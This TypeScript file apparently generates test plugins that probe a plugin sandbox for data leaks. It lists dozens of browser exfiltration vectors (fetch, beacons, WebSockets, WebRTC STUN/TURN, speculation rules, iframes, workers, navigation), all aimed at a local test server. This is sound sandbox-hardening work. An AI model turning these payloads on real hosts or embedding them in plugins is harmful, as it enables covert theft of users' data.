// Plugin code that tries to get data out. Plain script text, as a plugin author's build would be.

export interface Target {
  kind: string;
  /** http://127.0.0.1:port/hit/<id> */
  url: string;
  udp: number;
  tcp: number;
  /** A name Chrome resolves to this machine by itself. Its lookup shows in the net log. */
  host: string;
}

const SHARED = `
const keep = [];
const ws = (url) => url.replace("http", "ws");
const blob = (source) => URL.createObjectURL(new Blob([source], { type: "text/javascript" }));
const worker = (source) => keep.push(new Worker(blob(source)));
const later = (url) => fetchLater(url, { activateAfter: 0 });
`;

const PAGE = `
function element(tag, attributes, parent = document.body) {
  const node = document.createElement(tag);
  for (const [key, value] of Object.entries(attributes)) node.setAttribute(key, value);
  parent.append(node);
  return node;
}
async function webrtc(server) {
  const connection = new RTCPeerConnection({ iceServers: [server] });
  keep.push(connection);
  connection.createDataChannel("x");
  await connection.setLocalDescription(await connection.createOffer());
}
function speculate(rules) {
  const script = document.createElement("script");
  script.type = "speculationrules";
  script.textContent = JSON.stringify(rules);
  document.body.append(script);
}
const attacks = {
  fetch: (t) => fetch(t.url, { mode: "no-cors" }),
  fetchLater: (t) => later(t.url),
  xhr: (t) => { const x = new XMLHttpRequest(); x.open("GET", t.url); x.send(); },
  websocket: (t) => keep.push(new WebSocket(ws(t.url))),
  eventsource: (t) => keep.push(new EventSource(t.url)),
  webtransport: (t) => keep.push(new WebTransport("https://127.0.0.1:" + t.udp + "/")),
  sendBeacon: (t) => navigator.sendBeacon(t.url, "data"),
  image: (t) => element("img", { src: t.url }),
  audio: (t) => element("audio", { src: t.url, preload: "auto" }),
  cssUrl: (t) => (element("style", {}).textContent = 'body { background: url("' + t.url + '") }'),
  cssImport: (t) => (element("style", {}).textContent = '@import url("' + t.url + '");'),
  font: (t) => new FontFace("probe", 'url("' + t.url + '")').load(),
  scriptSrc: (t) => element("script", { src: t.url }),
  dynamicImport: (t) => import(t.url),
  stylesheet: (t) => element("link", { rel: "stylesheet", href: t.url }),
  modulePreload: (t) => element("link", { rel: "modulepreload", href: t.url }),
  manifestLink: (t) => element("link", { rel: "manifest", href: t.url }, document.head),
  video: (t) => element("video", { src: t.url, preload: "auto" }),
  object: (t) => element("object", { data: t.url }),
  embed: (t) => element("embed", { src: t.url }),
  anchorPing: (t) => element("a", { href: "#x", ping: t.url }).click(),
  formPost: (t) => {
    const form = element("form", { action: t.url, method: "post" });
    element("input", { name: "d", value: "secret" }, form);
    form.submit();
  },
  prefetch: (t) => element("link", { rel: "prefetch", href: t.url }, document.head),
  preload: (t) => element("link", { rel: "preload", as: "fetch", href: t.url }),
  prerender: (t) => element("link", { rel: "prerender", href: t.url }, document.head),
  speculationPrefetch: (t) =>
    speculate({ prefetch: [{ source: "list", urls: [t.url], eagerness: "immediate" }] }),
  speculationPrerender: (t) =>
    speculate({ prerender: [{ source: "list", urls: [t.url], eagerness: "immediate" }] }),
  preconnect: (t) => element("link", { rel: "preconnect", href: "http://" + t.host + ":" + t.tcp }),
  dnsPrefetch: (t) => element("link", { rel: "dns-prefetch", href: "//" + t.host }),
  navigateLocation: (t) => (location.href = t.url),
  navigateReplace: (t) => location.replace(t.url),
  navigationApi: (t) => navigation.navigate(t.url),
  navigateMetaRefresh: (t) => element("meta", { "http-equiv": "refresh", content: "0;url=" + t.url }),
  navigateAnchor: (t) => element("a", { href: t.url }).click(),
  nestedFrameSrc: (t) => element("iframe", { src: t.url }),
  nestedFrameFetch: (t) =>
    element("iframe", { srcdoc: "<script>fetch(" + JSON.stringify(t.url) + ', { mode: "no-cors" })</' + "script>" }),
  nestedFrameNavigate: (t) =>
    element("iframe", { srcdoc: "<script>location.href = " + JSON.stringify(t.url) + "</" + "script>" }),
  nestedFrameWebrtc: (t) =>
    element("iframe", {
      srcdoc: '<script>const p = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:' + t.udp +
        '" }] }); p.createDataChannel("x"); p.createOffer().then((o) => p.setLocalDescription(o));</' + "script>",
    }),
  workerFetch: (t) => worker("fetch(" + JSON.stringify(t.url) + ', { mode: "no-cors" })'),
  workerWebSocket: (t) => worker("new WebSocket(" + JSON.stringify(ws(t.url)) + ")"),
  workerImportScripts: (t) => worker("importScripts(" + JSON.stringify(t.url) + ")"),
  sharedWorker: (t) =>
    keep.push(new SharedWorker(blob("fetch(" + JSON.stringify(t.url) + ', { mode: "no-cors" })'))),
  webrtcStun: (t) => webrtc({ urls: "stun:127.0.0.1:" + t.udp }),
  webrtcTurnTcp: (t) =>
    webrtc({ urls: "turn:127.0.0.1:" + t.tcp + "?transport=tcp", username: "secret-in-username", credential: "x" }),
  webrtcHostname: (t) => webrtc({ urls: "stun:" + t.host + ":" + t.udp }),
};
// These need a real click.
const gestures = {
  windowOpen: (t) => window.open(t.url),
  topNavigation: (t) => (window.top.location.href = t.url),
  downloadLink: (t) => element("a", { href: t.url, download: "x" }).click(),
  formBlank: (t) => element("form", { action: t.url, target: "_blank" }).submit(),
};
`;

/** Runs in a worker, where there is no document. */
const WORKER = `
const attacks = {
  fetch: (t) => fetch(t.url, { mode: "no-cors" }),
  fetchLater: (t) => later(t.url),
  xhr: (t) => { const x = new XMLHttpRequest(); x.open("GET", t.url); x.send(); },
  websocket: (t) => keep.push(new WebSocket(ws(t.url))),
  eventsource: (t) => keep.push(new EventSource(t.url)),
  webtransport: (t) => keep.push(new WebTransport("https://127.0.0.1:" + t.udp + "/")),
  importScripts: (t) => importScripts(t.url),
  dynamicImport: (t) => import(t.url),
  font: (t) => new FontFace("probe", 'url("' + t.url + '")').load(),
  nestedWorker: (t) => worker("fetch(" + JSON.stringify(t.url) + ', { mode: "no-cors" })'),
};
`;

export const PAGE_KINDS = [...names(PAGE, 'const attacks', 'const gestures')];
export const GESTURE_KINDS = [...names(PAGE, 'const gestures')];
export const WORKER_KINDS = [...names(WORKER, 'const attacks')];

function names(source: string, from: string, to?: string): string[] {
  const part = source.slice(source.indexOf(from), to ? source.indexOf(to) : undefined);
  return [...part.matchAll(/^ {2}(\w+):/gm)].map((match) => match[1] as string);
}

/** Says it started before attacking, because some attacks replace the document. */
export function uiAttack(target: Target): string {
  return `var sandookPlugin = { mount(root, sdk) {
${SHARED}${PAGE}
const t = ${JSON.stringify(target)};
const gesture = gestures[t.kind];
sdk.records.put("report", "started", { value: true }).then(() => {
  if (!gesture) return attacks[t.kind](t);
  const button = element("button", { id: "go" }, root);
  button.textContent = "go";
  button.onclick = () => gesture(t);
  return sdk.records.put("report", "armed", { value: true });
}).catch(() => {});
} };`;
}

export function logicAttack(target: Target): string {
  return `var sandookPlugin = { actions: { async go(items, ctx) {
${SHARED}${WORKER}
const t = ${JSON.stringify(target)};
await ctx.sdk.records.put("report", "started", { value: true });
try { await Promise.race([attacks[t.kind](t), new Promise((r) => setTimeout(r, 300))]); } catch {}
await new Promise((r) => setTimeout(r, 1000));
return {};
} } };`;
}
